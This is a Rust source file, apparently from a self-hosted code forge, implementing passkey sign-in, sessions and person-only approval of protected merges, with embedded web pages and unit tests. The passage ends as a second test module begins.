fn branch_credits(dir: &std::path::Path, main: Option<&str>, sha: &str) -> Vec<String> {
    let range = main.map_or(sha.to_string(), |m| format!("{m}..{sha}"));
    let Ok(o) = std::process::Command::new("git").arg("--git-dir").arg(dir).args(["log", "--reverse", "--format=%an <%ae>%x1f%B%x1e", &range]).output() else { return vec![] };
    let text = String::from_utf8_lossy(&o.stdout).to_string();
    let (mut writers, mut co): (Vec<String>, Vec<String>) = (vec![], vec![]);
    for rec in text.split('\x1e').filter(|r| !r.trim().is_empty()) {
        let (who, msg) = rec.trim_start_matches('\n').split_once('\x1f').unwrap_or((rec, ""));
        writers.push(who.trim().to_string());
        for l in msg.lines() {
            let l = l.trim();
            if let (Some(k), Some(v)) = (l.get(..15), l.get(15..))
                && k.eq_ignore_ascii_case("co-authored-by:")
            {
                co.push(v.trim().to_string());
            }
        }
    }
    let mut seen = std::collections::HashSet::new();
    writers.into_iter().chain(co).filter(|c| seen.insert(c.to_ascii_lowercase())).collect()
}

/// The word for where a request stands, and what the person is told (nothing while it can be
/// signed).
fn said(s: &crate::merge_asks::Standing) -> (String, Option<String>) {
    use crate::merge_asks::Standing;
    let (state, message) = match s {
        Standing::Open => return ("open".into(), None),
        Standing::Approved => ("approved", "This was already approved."),
        Standing::Refused => ("refused", "This was refused."),
        Standing::Expired => ("expired", "This request has expired: one in free text stays open for an hour. Ask again."),
        Standing::Parked => ("parked", "The branch has moved on; this page shows the new version as soon as its merge is asked for."),
        Standing::Idle => ("idle", "Nothing is waiting for this right now: reload in a moment."),
        Standing::Stale => ("stale", "The protected change no longer matches what this approval names, so it can't be signed. Ask again."),
        Standing::Unreadable => ("unreadable", "mf can't check this request right now, so it can't be signed. Try again."),
        Standing::Ended(kind, why) => {
            let message = match kind.as_str() {
                "replaced" => "Replaced: the protected files changed since this was asked.".to_string(),
                "merged" => "Merged already: there is nothing left to approve.".to_string(),
                _ => format!("Withdrawn: {why}."),
            };
            return (kind.clone(), Some(message));
        }
    };
    (state.into(), Some(message.into()))
}

/// Where `a` stands for signing, recorded if it ended.
fn stands(root: &Root, c: &rusqlite::Connection, a: &crate::merge_asks::Ask) -> Result<crate::merge_asks::Standing, Error> {
    let s = crate::merge_asks::standing(root, c, a, true);
    crate::merge_asks::settle(c, a, &s).map_err(|e| Error::Internal(e.into()))?;
    Ok(s)
}

/// Refuses unless `a` can be signed now: the request still stands, and a protected merge's whole
/// diff can be shown.
fn must_be_open(root: &Root, c: &rusqlite::Connection, a: &crate::merge_asks::Ask) -> Result<(), Error> {
    let (state, message) = said(&stands(root, c, a)?);
    if let Some(m) = message {
        return Err(Error::Refused(json!({ "error": m, "state": state })));
    }
    if let Some(why) = merge_signable(root, &a.action).refusal() {
        return Err(Error::Refused(json!({ "error": why })));
    }
    Ok(())
}

/// `GET /api/approvals/<id>/options` (public): what the page shows. It makes no challenge: that
/// is made when the person starts to sign. A request that can't be signed says what happened, and
/// where the branch's open request is, worked out now.
pub fn approve_options(root: &Root, id: &str) -> Result<Value, Error> {
    web(root)?;
    let c = crate::merge_asks::db(root).map_err(Error::Internal)?;
    let a = approval(&c, id)?;
    let (state, message) = said(&stands(root, &c, &a)?);
    let open = message.is_none();
    let note = (open && a.merge().is_none() && a.expires - a.created <= APPROVAL_TTL).then_some("A request in free text stays open for one hour.");
    Ok(json!({
        "user": a.user,
        "action": a.action,
        "action_shown": spelled(&a.action),
        "state": state,
        "message": message,
        "current": if open { None } else { crate::merge_asks::current(&c, &a).map(|id| format!("/ui/approve/{id}")) },
        "note": note,
        "review": if open { merge_review(root, &a.action) } else { Value::Null },
    }))
}

/// `POST /api/approvals/<id>/challenge` (public) `{action}`, the text the page shows: what the
/// browser's get() needs for one signing of it.
pub fn approve_challenge(root: &Root, id: &str, body: &Value) -> Result<Value, Error> {
    let w = web(root)?;
    let c = crate::merge_asks::db(root).map_err(Error::Internal)?;
    let a = approval(&c, id)?;
    must_be_open(root, &c, &a)?;
    if body.get("action").and_then(Value::as_str) != Some(a.action.as_str()) {
        return Err(Error::Refused(json!({ "error": "The request changed since you opened this page: reload it and read it again." })));
    }
    let allow: Vec<Value> = credentials(&c, &a.user)?.iter().map(|(k, _)| json!({ "type": "public-key", "id": b64u(&k.id) })).collect();
    let challenge_id = random_hex(16);
    let nonce: Vec<u8> = (0..32).map(|_| rand::random::<u8>()).collect();
    c.execute("DELETE FROM approval_challenges WHERE expires <= ?1", [now()]).map_err(|e| Error::Internal(e.into()))?;
    c.execute(
        "INSERT INTO approval_challenges (id, approval, action, nonce, expires) VALUES (?1, ?2, ?3, ?4, ?5)",
        rusqlite::params![challenge_id, id, a.action, nonce, now() + CHALLENGE_TTL],
    )
    .map_err(|e| Error::Internal(e.into()))?;
    Ok(json!({
        "challenge_id": challenge_id,
        "challenge": b64u(&decision_challenge(&nonce, &a.action)),
        "rpId": w.rp_id,
        "allowCredentials": allow,
        "userVerification": "required",
        "timeout": 120000,
    }))
}

/// `POST /api/approvals/<id>/finish` (public): the browser's get() answer; approves if it checks
/// out, the challenge is this request's, unused and fresh, and the protected files are still the
/// ones the text names.
pub fn approve_finish(root: &Root, id: &str, body: &Value) -> Result<Value, Error> {
    let w = web(root)?;
    let s = |k: &str| body.get(k).and_then(Value::as_str).ok_or_else(|| Error::BadRequest(format!("{k} is required")));
    let c = crate::merge_asks::db(root).map_err(Error::Internal)?;
    let a = approval(&c, id)?;
    must_be_open(root, &c, &a)?;
    let lapsed = || Error::Refused(json!({ "error": "This signing has lapsed or was used: reload the page and sign again." }));
    let challenge_id = body.get("challenge_id").and_then(Value::as_str).ok_or_else(lapsed)?;
    let (action, nonce): (String, Vec<u8>) = c
        .query_row(
            "SELECT action, nonce FROM approval_challenges WHERE id = ?1 AND approval = ?2 AND used = 0 AND expires > ?3",
            rusqlite::params![challenge_id, id, now()],
            |r| Ok((r.get(0)?, r.get(1)?)),
        )
        .map_err(|_| lapsed())?;
    if action != a.action {
        return Err(Error::Refused(json!({ "error": "The request changed while you were signing: reload the page and read it again." })));
    }
    let cred_id = s("id")?;
    let (cred, _) = credentials(&c, &a.user)?
        .into_iter()
        .find(|(k, _)| b64u(&k.id) == cred_id)
        .ok_or_else(|| Error::Forbidden(format!("that passkey isn't one of {}'s", a.user)))?;
    let b = |k: &str| -> Result<Vec<u8>, Error> { unb64u(s(k)?).map_err(|e| Error::BadRequest(e.to_string())) };
    let (cdj, ad, sig) = (b("clientDataJSON")?, b("authenticatorData")?, b("signature")?);
    let count = w
        .rp()
        .verify_assertion(&decision_challenge(&nonce, &a.action), &cred, &cdj, &ad, &sig)
        .map_err(|e| Error::Forbidden(format!("the approval didn't check out: {e}")))?;
    let tx = rusqlite::Transaction::new_unchecked(&c, rusqlite::TransactionBehavior::Immediate).map_err(|e| Error::Internal(e.into()))?;
    if tx.execute("UPDATE approval_challenges SET used = 1 WHERE id = ?1 AND used = 0", [challenge_id]).map_err(|e| Error::Internal(e.into()))? != 1 {
        return Err(lapsed());
    }
    // The nonce this signature answers is kept with it, so it can be checked again.
    if tx
        .execute(
            "UPDATE approvals SET state = 'approved', cred = ?1, cdj = ?2, ad = ?3, sig = ?4, decided = ?5, nonce = ?7
             WHERE id = ?6 AND state = 'waiting' AND ended IS NULL AND expires > ?5 AND action = ?8",
            rusqlite::params![cred_id, cdj, ad, sig, now(), id, nonce, a.action],
        )
        .map_err(|e| Error::Internal(e.into()))?
        != 1
    {
        return Err(Error::Refused(json!({ "error": "This approval isn't waiting any more: reload the page." })));
    }
    tx.execute("UPDATE passkeys SET sign_count = ?1 WHERE id = ?2", rusqlite::params![count as i64, cred_id]).map_err(|e| Error::Internal(e.into()))?;
    tx.commit().map_err(|e| Error::Internal(e.into()))?;
    crate::audit::append_file(&root.audit_path(), &a.user, "approval", json!({ "id": id, "user": a.user, "action": a.action, "passkey": cred_id }))?;
    // A token's renewal (mf-hz1.6) takes effect at once; anything else is acted on by its asker.
    if let Err(e) = crate::token_renewal::renew(root, id) {
        eprintln!("mf: renewing the token of approval {id}: {e:#}");
    }
    Ok(json!({ "id": id, "state": "approved", "action": a.action }))
}

/// The role a person signs in with: the highest of their own (not an agent's) live tokens. None if
/// they have none, which keeps a person whose tokens were all revoked from signing in.
fn person_role(root: &Root, user: &str) -> Result<Option<crate::config::Role>, Error> {
    use crate::config::Role;
    let users = root.users().map_err(Error::Internal)?;
    let t = chrono::Utc::now();
    let roles: Vec<Role> = users.tokens.iter().filter(|e| e.user == user && e.agent.is_none() && !e.expired_at(t)).map(|e| if e.read_only { Role::Reader } else { e.role }).collect();
    Ok([Role::Owner, Role::Agent, Role::Reader].into_iter().find(|r| roles.contains(r)))
}

/// `POST /api/signin/options` (public): a challenge to sign in with any enrolled passkey.
pub fn signin_options(root: &Root) -> Result<Value, Error> {
    let w = web(root)?;
    let id = random_hex(16);
    let challenge: Vec<u8> = (0..32).map(|_| rand::random::<u8>()).collect();
    let c = db(root)?;
    c.execute("DELETE FROM signin_challenges WHERE expires < ?1", [now()]).map_err(|e| Error::Internal(e.into()))?;
    c.execute("INSERT INTO signin_challenges (id, challenge, expires) VALUES (?1, ?2, ?3)", rusqlite::params![id, challenge, now() + SIGNIN_TTL])
        .map_err(|e| Error::Internal(e.into()))?;
    Ok(json!({ "id": id, "challenge": b64u(&challenge), "rpId": w.rp_id, "userVerification": "required", "timeout": 120000 }))
}

/// `POST /api/signin/finish` (public): the browser's get() answer. If it checks out, a new
/// session: what it says, and the cookie's secret (kept only hashed).
pub fn signin_finish(root: &Root, body: &Value) -> Result<(Value, String), Error> {
    let w = web(root)?;
    let s = |k: &str| body.get(k).and_then(Value::as_str).ok_or_else(|| Error::BadRequest(format!("{k} is required")));
    let c = db(root)?;
    let (ch_id, cred_id) = (s("challenge_id")?, s("id")?);
    let row: Option<(Vec<u8>, i64, i64)> = c
        .query_row("SELECT challenge, expires, used FROM signin_challenges WHERE id = ?1", [ch_id], |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)))
        .ok();
    let challenge = match row {
        Some((ch, exp, 0)) if exp > now() => ch,
        _ => return Err(Error::Forbidden("this sign-in has expired or was used: reload the page".into())),
    };
    let user: String = c
        .query_row("SELECT user FROM passkeys WHERE id = ?1", [cred_id], |r| r.get(0))
        .map_err(|_| Error::Forbidden("that passkey isn't enrolled here".into()))?;
    let (cred, _) = credentials(&c, &user)?.into_iter().find(|(k, _)| b64u(&k.id) == cred_id).ok_or_else(|| Error::Forbidden("that passkey isn't enrolled here".into()))?;
    let b = |k: &str| -> Result<Vec<u8>, Error> { unb64u(s(k)?).map_err(|e| Error::BadRequest(e.to_string())) };
    let (cdj, ad, sig) = (b("clientDataJSON")?, b("authenticatorData")?, b("signature")?);
    let count = w.rp().verify_assertion(&challenge, &cred, &cdj, &ad, &sig).map_err(|e| Error::Forbidden(format!("the sign-in didn't check out: {e}")))?;
    if person_role(root, &user)?.is_none() {
        return Err(Error::Forbidden(format!("{user} has no live token of their own, so can't sign in")));
    }
    let secret = random_hex(32);
    let t = now();
    let tx = c.unchecked_transaction().map_err(|e| Error::Internal(e.into()))?;
    if tx.execute("UPDATE signin_challenges SET used = 1 WHERE id = ?1 AND used = 0", [ch_id]).map_err(|e| Error::Internal(e.into()))? != 1 {
        return Err(Error::Forbidden("this sign-in was used: reload the page".into()));
    }
    tx.execute("UPDATE passkeys SET sign_count = ?1 WHERE id = ?2", rusqlite::params![count as i64, cred_id]).map_err(|e| Error::Internal(e.into()))?;
    tx.execute("DELETE FROM sessions WHERE expires < ?1", [t]).map_err(|e| Error::Internal(e.into()))?;
    tx.execute(
        "INSERT INTO sessions (sha256, user, passkey, created, expires) VALUES (?1, ?2, ?3, ?4, ?5)",
        rusqlite::params![crate::config::hash_token(&secret), user, cred_id, t, t + SESSION_TTL],
    )
    .map_err(|e| Error::Internal(e.into()))?;
    tx.commit().map_err(|e| Error::Internal(e.into()))?;
    crate::audit::append_file(&root.audit_path(), &user, "signin", json!({ "user": user, "passkey": cred_id }))?;
    let expires = chrono::DateTime::from_timestamp(t + SESSION_TTL, 0).map(|x| x.to_rfc3339());
    Ok((json!({ "user": user, "expires": expires }), secret))
}

/// The principal a session cookie's secret signs in as: the person, read-only, for every repo.
/// Reads only, so nothing a page does with it changes anything; changes (approve, merge, tokens)
/// take a fresh passkey approval of their own.
pub fn session_principal(root: &Root, secret: &str) -> Option<Principal> {
    let c = db(root).ok()?;
    let (user, expires): (String, i64) = c
        .query_row("SELECT user, expires FROM sessions WHERE sha256 = ?1", [crate::config::hash_token(secret)], |r| Ok((r.get(0)?, r.get(1)?)))
        .ok()?;
    if expires <= now() {
        return None;
    }
    // Checked each time: revoking a person's tokens ends their sessions too.
    let role = person_role(root, &user).ok()??;
    Some(Principal { user, role, agent: None, repos: None, read_repos: None, expires: chrono::DateTime::from_timestamp(expires, 0).map(|x| x.to_rfc3339()), read_only: true, push: None, no_merge: false })
}

/// `POST /api/signout` (public): ends the cookie's session, if any.
pub fn signout(root: &Root, secret: Option<&str>) -> Result<Value, Error> {
    if let Some(s) = secret {
        db(root)?.execute("DELETE FROM sessions WHERE sha256 = ?1", [crate::config::hash_token(s)]).map_err(|e| Error::Internal(e.into()))?;
    }
    Ok(json!({ "signed_out": true }))
}

pub(crate) const PAGE_HEAD: &str = r#"<!doctype html><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>microforge</title><link rel="stylesheet" href="/ui/static/ma/ma.css"><link rel="stylesheet" href="/ui/static/ma/styles/rooms.css"><link rel="stylesheet" href="/ui/static/mf.css">
<script>
// Moving between pages is moving between rooms (ma's rooms.css, Alex 2026-12-06): going deeper (a
// repo's CI, a branch's run) rises, going back settles, across stays level. Depth is the path's.
if ('onpagereveal' in window) {
  const depth = () => location.pathname.split('/').filter(Boolean).length;
  addEventListener('pageswap', () => sessionStorage.setItem('mf-depth', String(depth())));
  addEventListener('pagereveal', e => {
    if (!e.viewTransition) return;
    const s = sessionStorage.getItem('mf-depth'), from = s === null ? depth() : Number(s), to = depth();
    e.viewTransition.types.add(to > from ? 'deeper' : to < from ? 'back' : 'across');
  });
}
// A row whose state changed since the last refresh settles in, once (Alex, 2026-12-06): `seen` maps
// a row's key to its last state; the first draw only records.
const seen = new Map();
function settle(root) {
  for (const tr of root.querySelectorAll('[data-key]')) {
    const was = seen.get(tr.dataset.key), now = tr.dataset.state;
    if (was !== undefined && was !== now) tr.classList.add('mf-settle');
    seen.set(tr.dataset.key, now);
  }
}
// The pages draw records with ma's parts (docs/parts.html): a .ma-list of rows inside a section
// whose .ma-section-head carries its heading and count. These make one from plain values or nodes.
const mfNode = x => x instanceof Node ? x : document.createTextNode(x == null ? '' : String(x));
function mfSpan(cls, xs) { const s = document.createElement('span'); if (cls) s.className = cls; for (const x of xs) s.append(mfNode(x)); return s; }
function mfList(rows) {
  const ul = document.createElement('ul'); ul.className = 'ma-list';
  for (const r of rows) {
    const li = document.createElement('li');
    if (r.tone) li.dataset.tone = r.tone;
    if (r.cls) li.className = r.cls;
    if (r.on) li.classList.add('on');
    if (r.key) { li.dataset.key = r.key[0]; li.dataset.state = r.key[1]; }
    if (r.click) li.onclick = r.click;
    if (r.id != null && r.id !== '') li.append(mfSpan('ma-list-id', [r.id]));
    li.append(mfSpan('ma-list-name', [r.name == null ? '' : r.name]));
    if (r.end != null && r.end !== '') li.append(mfSpan('ma-list-end', Array.isArray(r.end) ? r.end : [r.end]));
    const sub = (r.sub || []).filter(x => x != null && x !== '');
    // Each fact its own element: bare strings side by side make one flex item and run together.
    if (sub.length) li.append(mfSpan('ma-list-sub', sub.map(x => x instanceof Node ? x : mfSpan('', [x]))));
    if (r.actions && r.actions.length) li.append(mfSpan('ma-row-actions', r.actions));
    ul.append(li);
  }
  return ul;
}
function mfHead(title, count, level) {
  const head = document.createElement('header'); head.className = 'ma-section-head';
  const h = document.createElement(level || 'h2'); h.textContent = title; head.append(h);
  if (count != null) head.append(mfSpan('ma-n', [count]));
  return head;
}
function mfSection(title, rows, opts) {
  opts = opts || {};
  const box = document.createElement('section'); box.className = 'mf-section';
  const head = mfHead(title, rows.length || opts.count, opts.level);
  for (const x of opts.head || []) head.append(mfNode(x));
  box.append(head);
  if (!rows.length) { const p = document.createElement('p'); p.className = 'none'; p.textContent = opts.empty || 'Empty.'; box.append(p); }
  else box.append(mfList(rows));
  return box;
}
// ma's .ma-id part: a machine id at the line's size, and its button copies the full value on a
// click, saying " copied" through ma's stylesheet (ma's copyIds, in CSS only here).
function mfCodeId(text, full) { const c = document.createElement('code'); c.className = 'ma-id'; if (full) c.title = full; c.textContent = text; return c; }
function mfId(text, full) { const b = document.createElement('button'); b.type = 'button'; b.className = 'ma-id'; if (full) { b.dataset.full = full; b.title = full; } b.textContent = text; return b; }
function copyIds() {
  document.addEventListener('click', e => {
    const b = e.target && e.target.closest && e.target.closest('button.ma-id[data-full]');
    if (!b) return;
    const done = ok => { b.dataset.maCopied = ok ? '' : 'failed'; clearTimeout(b.mfCopy); b.mfCopy = setTimeout(() => { delete b.dataset.maCopied; }, 1500); };
    if (navigator.clipboard && navigator.clipboard.writeText) navigator.clipboard.writeText(b.dataset.full).then(() => done(true), () => done(false));
    else done(false);
  });
}
copyIds();
const b64u = b => btoa(String.fromCharCode(...new Uint8Array(b))).replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
const unb64u = s => Uint8Array.from(atob(s.replace(/-/g,'+').replace(/_/g,'/') + '==='.slice((s.length+3)%4)), c => c.charCodeAt(0));
async function post(path, body) { const r = await fetch(path, {method:'POST', headers:{'content-type':'application/json'}, body: JSON.stringify(body)}); const j = await r.json(); if (!r.ok) throw new Error(j.error || r.status); return j; }
function say(t) { document.getElementById('out').textContent = t; }
// How long ago an RFC 3339 time was, and a duration in seconds, as people say them (mf-v5v).
function ago(iso) { const t = Date.parse(iso); if (!t) return ''; const s = Math.max(0, (Date.now() - t) / 1000);
  return s < 60 ? 'now' : s < 3600 ? Math.round(s / 60) + ' min ago' : s < 86400 ? Math.round(s / 3600) + ' h ago' : Math.round(s / 86400) + ' d ago'; }
// A clock time in the reader's own zone, named (mf-28z3): a bare time is ambiguous.
function clockZone(d) { return d.toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', hour12: false, timeZoneName: 'short' }); }
// A full date and time with its zone, for a title or the rare visible time.
function fullWhen(t) { const d = t instanceof Date ? t : new Date(t); return isNaN(d.getTime()) ? '' : d.toLocaleString([], { year: 'numeric', month: 'short', day: 'numeric', hour: '2-digit', minute: '2-digit', hour12: false, timeZoneName: 'short' }); }
// A board that couldn't be rebuilt (mf-pg06.8): since when, with the day when that isn't today.
function oldWords(at) { const d = new Date(at), day = d.toDateString() === new Date().toDateString() ? '' : ' on ' + d.getDate() + ' ' + 'Jan Feb Mar Apr May Jun Jul Aug Sep Oct Nov Dec'.split(' ')[d.getMonth()]; return 'mf couldn\'t work this out again: it shows how things stood at ' + clockZone(d) + day + '.'; }
function took(s) { return s == null ? '' : s < 90 ? Math.round(s) + ' s' : s < 5400 ? Math.round(s / 60) + ' min' : s < 86400 ? (s / 3600).toFixed(1) + ' h' : (s / 86400).toFixed(1) + ' d'; }
</script><body class="ma-grid">"#;

/// `GET /ui/enrol?code=...`: makes a passkey for the code's person.
pub fn enrol_page() -> String {
    format!(
        r#"{PAGE_HEAD}
<h1>Enrol a passkey</h1><p>This makes a passkey for microforge on this device. It is how you approve what only a person may.</p>
<form class="ma-form" id="enrol"><label for="name">Name it</label><input id="name" value="" placeholder="e.g. laptop"><div class="ma-form-actions"><button id="go" type="button">Make the passkey</button></div></form><div id="out"></div>
<script>
const code = new URLSearchParams(location.search).get('code');
document.getElementById('go').onclick = async () => {{ try {{
  const o = await post('/api/passkeys/enrol/options', {{code}});
  o.challenge = unb64u(o.challenge); o.user.id = unb64u(o.user.id); o.excludeCredentials = o.excludeCredentials.map(c => ({{...c, id: unb64u(c.id)}}));
  const c = await navigator.credentials.create({{publicKey: o}});
  const r = await post('/api/passkeys/enrol/finish', {{code, name: document.getElementById('name').value, clientDataJSON: b64u(c.response.clientDataJSON), attestationObject: b64u(c.response.attestationObject)}});
  say('Enrolled ' + r.name + ' for ' + r.user + '.');
}} catch (e) {{ say('Not enrolled: ' + e.message); }} }};
</script>"#
    )
}

/// `GET /ui/approve/<id>`: shows the action and signs it. For a merge it shows the protected
/// change first (exact moves, then any patch), then its branch's title, author, reviewer and
/// links. The paths and patch wrap in the page's columns. A failed load hides the action and
/// button and says what happened.
pub fn approve_page() -> String {
    format!(
        r#"{PAGE_HEAD}
<script>document.body.classList.add('mf-approve');</script>
<h1>Approve</h1><p id="who"></p><div id="review"></div><pre id="action">…</pre><div id="out" role="status" aria-live="polite" aria-atomic="true"></div><button id="go" disabled>Approve with my passkey</button><p id="onward"><a href="/ui/needs">What needs you</a></p>
<script>
const id = location.pathname.split('/').pop(); let o;
function el(t, c, text) {{ const e = document.createElement(t); if (c) e.className = c; if (text != null) e.textContent = text; return e; }}
function callout(text, tone) {{ const c = el('div', 'ma-callout', text); if (tone) c.dataset.tone = tone; return c; }}
function showReview(r) {{
  const box = document.getElementById('review'); if (!r) return true;
  if (r.problem) box.append(callout(r.problem, 'problem'));
  if (r.moves) box.append(el('h2', null, 'Exact moves (same content and mode)'), el('pre', 'mf-bytes', r.moves));
  if ((r.paths || []).length) box.append(el('h2', null, 'Protected files: ' + r.paths.join(', ')));
  if (r.diff_note) box.append(callout(r.diff_note));
  if (r.diff) {{
    const d = el('pre'); d.id = 'diff';
    const marks = r.diff_marks || []; let at = 0, m = 0;
    for (const line of r.diff.split('\n')) {{
      const s = el('span', line.startsWith('+') && !line.startsWith('+++') ? 'add' : line.startsWith('-') && !line.startsWith('---') ? 'del' : null);
      let from = 0;
      while (m < marks.length && marks[m][0] < at + line.length) {{
        const i = marks[m][0] - at, end = i + marks[m][1];
        s.append(line.slice(from, i), el('span', 'mark', line.slice(i, end))); from = end; m++;
      }}
      // Keep the patch's exact line endings, including a cut ending mid-line.
      const newline = at + line.length < r.diff.length ? '\n' : '';
      if (line || newline) {{ s.append(line.slice(from) + newline); d.append(s); }}
      at += line.length + newline.length;
    }}
    box.append(d);
  }}
  const dl = el('dl', 'ma-facts');
  for (const [k, v] of [['Branch', r.branch], ['Title', r.title], ['Author', r.author], ['Commit author', r.commit_author || ''], ['Pushed by', r.pushed_by || 'none recorded'], ['Co-authors', (r.co_authors || []).join(', ') || 'none'], ['Reviewer', r.reviewer || 'none recorded'], ['Commit', r.sha]]) {{
    const exact = k === 'Branch' || k === 'Commit';
    dl.append(el('dt', null, k), el('dd', exact ? 'ma-exact' : null, v));
  }}
  box.append(dl);
  if (r.links) {{ const a = el('a', null, 'The whole diff and review'); a.href = r.links.review; box.append(a); }}
  return r.diff_ok;
}}
function fail(text) {{
  document.getElementById('who').hidden = true;
  document.getElementById('action').hidden = true;
  const go = document.getElementById('go'); go.hidden = true; go.disabled = true;
  say(text);
}}
function revealAnswer() {{
  const out = document.getElementById('out');
  const said = out.textContent ? out : document.querySelector('#review .ma-callout');
  const go = document.getElementById('go');
  if (said) said.scrollIntoView({{block: 'nearest'}});
  if (!go.hidden) go.scrollIntoView({{block: 'nearest'}});
  if (said) said.scrollIntoView({{block: 'nearest'}});
}}
async function load() {{
  let r, data;
  try {{ r = await fetch('/api/approvals/' + id + '/options'); }} catch (e) {{
    fail('mf could not be reached, so this approval did not load. Check the connection and reload the page.');
    return false;
  }}
  try {{ data = await r.json(); }} catch (e) {{ data = null; }}
  if (r.status === 404) {{ fail('No approval has this id. Check the link, or ask for a new approval.'); return false; }}
  if (!r.ok || !data) {{
    const said = data && data.error ? String(data.error) : 'HTTP ' + r.status;
    fail('mf could not load this approval. Reload the page, or ask for a new approval. The server said: ' + said + (/[.!?]$/.test(said) ? '' : '.'));
    return false;
  }}
  o = data;
  const who = document.getElementById('who'), action = document.getElementById('action'), go = document.getElementById('go');
  who.hidden = false; action.hidden = false; go.hidden = false;
  who.textContent = 'Asked of ' + o.user + ':'; action.textContent = o.action_shown || o.action;
  const box = document.getElementById('review'); box.replaceChildren();
  if (o.message) box.append(callout(o.message, ['approved', 'merged'].includes(o.state) ? 'info' : ['parked', 'idle'].includes(o.state) ? null : 'problem'));
  if (o.note) box.append(el('p', null, o.note));
  if (o.current) {{ const a = el('a', null, 'The request that stands now'); a.href = o.current; box.append(a); }}
  go.disabled = !!o.message || !showReview(o.review);
  return true;
}}
load();
// Disabled while signing, so there is one get() at a time; load() enables it again only if the
// request can still be signed. A held Enter must not start another signing when focus returns.
document.getElementById('go').addEventListener('keydown', e => {{ if (e.repeat) e.preventDefault(); }});
document.getElementById('go').onclick = async () => {{
  const go = document.getElementById('go'); go.disabled = true; say('Waiting for your passkey…'); revealAnswer();
  try {{
    const s = await post('/api/approvals/' + id + '/challenge', {{action: o.action}});
    const c = await navigator.credentials.get({{publicKey: {{challenge: unb64u(s.challenge), rpId: s.rpId, allowCredentials: s.allowCredentials.map(x => ({{...x, id: unb64u(x.id)}})), userVerification: 'required', timeout: s.timeout}}}});
    await post('/api/approvals/' + id + '/finish', {{challenge_id: s.challenge_id, id: c.id, clientDataJSON: b64u(c.response.clientDataJSON), authenticatorData: b64u(c.response.authenticatorData), signature: b64u(c.response.signature)}});
    say('Approved.');
  }} catch (e) {{
    // The browser's refusal says its own words and a web address; a cancelled or timed-out
    // passkey says this instead, and no browser address ever reaches the page (mf-up6x).
    const refusal = e && (e.name === 'NotAllowedError' || e.name === 'AbortError');
    const plain = String((e && e.message) || '').replace(/\s*See:\s*https?:\/\/\S+/gi, '').replace(/https?:\/\/\S+/gi, '').trim() || 'the passkey failed.';
    // The answer to finish can be lost after it approved: the request says which.
    const known = await load();
    if (!known) say('Could not tell whether it was approved: reload the page. (' + plain + ')');
    else if (o.state === 'approved') {{ document.getElementById('review').replaceChildren(); say('Approved.'); }}
    else if (o.message) {{
      say('');
      const c = document.querySelector('#review .ma-callout');
      if (c) {{ c.tabIndex = -1; c.focus({{preventScroll: true}}); }}
    }}
    else {{
      say(refusal ? 'Not approved: cancelled, or it took too long. Nothing was signed.' : 'Not approved: ' + plain);
      if (!go.disabled) go.focus({{preventScroll: true}});
    }}
  }}
  revealAnswer();
}};
</script>"#
    )
}

/// `GET /ui/signin[?next=/ui/...]`: signs in with a passkey, then goes to `next`.
pub fn signin_page() -> String {
    format!(
        r#"{PAGE_HEAD}
<h1>Sign in to microforge</h1><p>With a passkey you have enrolled here (mf passkey enrol). Signed in, you can look at everything you may read; changes still ask your passkey each time.</p>
<button id="go">Sign in with my passkey</button><div id="out"></div>
<script>
document.getElementById('go').onclick = async () => {{ try {{
  const o = await post('/api/signin/options', {{}});
  const c = await navigator.credentials.get({{publicKey: {{challenge: unb64u(o.challenge), rpId: o.rpId, userVerification: 'required', timeout: o.timeout}}}});
  const r = await post('/api/signin/finish', {{challenge_id: o.id, id: c.id, clientDataJSON: b64u(c.response.clientDataJSON), authenticatorData: b64u(c.response.authenticatorData), signature: b64u(c.response.signature)}});
  const next = new URLSearchParams(location.search).get('next') || '';
  if (/^\/ui\/[A-Za-z0-9_\/.\-]*$/.test(next) && !next.startsWith('/ui/signin')) location.href = next; else say('Signed in as ' + r.user + ' until ' + r.expires + '.');
}} catch (e) {{ say('Not signed in: ' + e.message); }} }};
</script>"#
    )
}

#[cfg(test)]
mod person_tests {
    use super::*;
    use crate::config::Role;

    fn who(role: Role, agent: Option<&str>) -> Principal {
        Principal { user: "alex".into(), role, agent: agent.map(String::from), repos: None, read_repos: None, expires: None, read_only: false, push: None, no_merge: false }
    }

    #[test]
    fn passkey_asks_say_what_to_configure_or_enrol() {
        let tmp = tempfile::tempdir().unwrap();
        let root = Root::new(tmp.path());
        root.ensure().unwrap();
        std::fs::write(&root.config, "").unwrap();
        let e = format!("{}", ask(&root, "alex", "mf", "approve this").unwrap_err());
        assert!(e.contains("no [web]") && e.contains("origin") && e.contains("rp_id") && e.contains("docs/manual.md"), "{e}");
        std::fs::write(&root.config, "[web]\norigin = \"http://localhost:1234\"\nrp_id = \"localhost\"\n").unwrap();
        let e = format!("{}", ask(&root, "alex", "mf", "approve this").unwrap_err());
        assert!(e.contains("alex has no passkey to approve with") && e.contains("mf passkey enrol"), "{e}");
    }

    #[test]
    fn only_a_persons_own_owner_token_manages_passkeys() {
        assert!(principal_is_person(&who(Role::Owner, None)).is_ok());
        let mut bad = vec![who(Role::Owner, Some("claude")), who(Role::Agent, None), who(Role::Agent, Some("dev1")), who(Role::Reader, None), who(Role::Owner, Some("runner.ci"))];
        let mut nm = who(Role::Owner, None);
        nm.no_merge = true;
        bad.push(nm);
        let mut ro = who(Role::Owner, None);
        ro.read_only = true;
        bad.push(ro);
        for p in bad {
            assert!(matches!(principal_is_person(&p), Err(Error::Forbidden(_))), "{p:?}");
        }
    }

    #[test]
    fn the_enrol_and_revoke_endpoints_refuse_all_but_a_persons_own_token() {
        let tmp = tempfile::tempdir().unwrap();
        let root = Root::new(tmp.path());
        let mut nm = who(Role::Owner, None);
        nm.no_merge = true;
        let mut ro = who(Role::Owner, None);
        ro.read_only = true;
        for p in [who(Role::Owner, Some("claude")), who(Role::Agent, None), nm, ro, who(Role::Owner, Some("runner.ci"))] {
            assert!(matches!(enrol_code(&root, &p), Err(Error::Forbidden(_))), "enrol {p:?}");
            assert!(matches!(revoke(&root, &p, "any"), Err(Error::Forbidden(_))), "revoke {p:?}");
        }
        // A person's own owner token passes the guard (here it stops later: no [web], no such passkey).
        let me = who(Role::Owner, None);
        assert!(!matches!(enrol_code(&root, &me), Err(Error::Forbidden(_))));
        assert!(!matches!(revoke(&root, &me, "any"), Err(Error::Forbidden(_))));
    }
}

#[cfg(test)]
mod review_tests {
    use super::*;
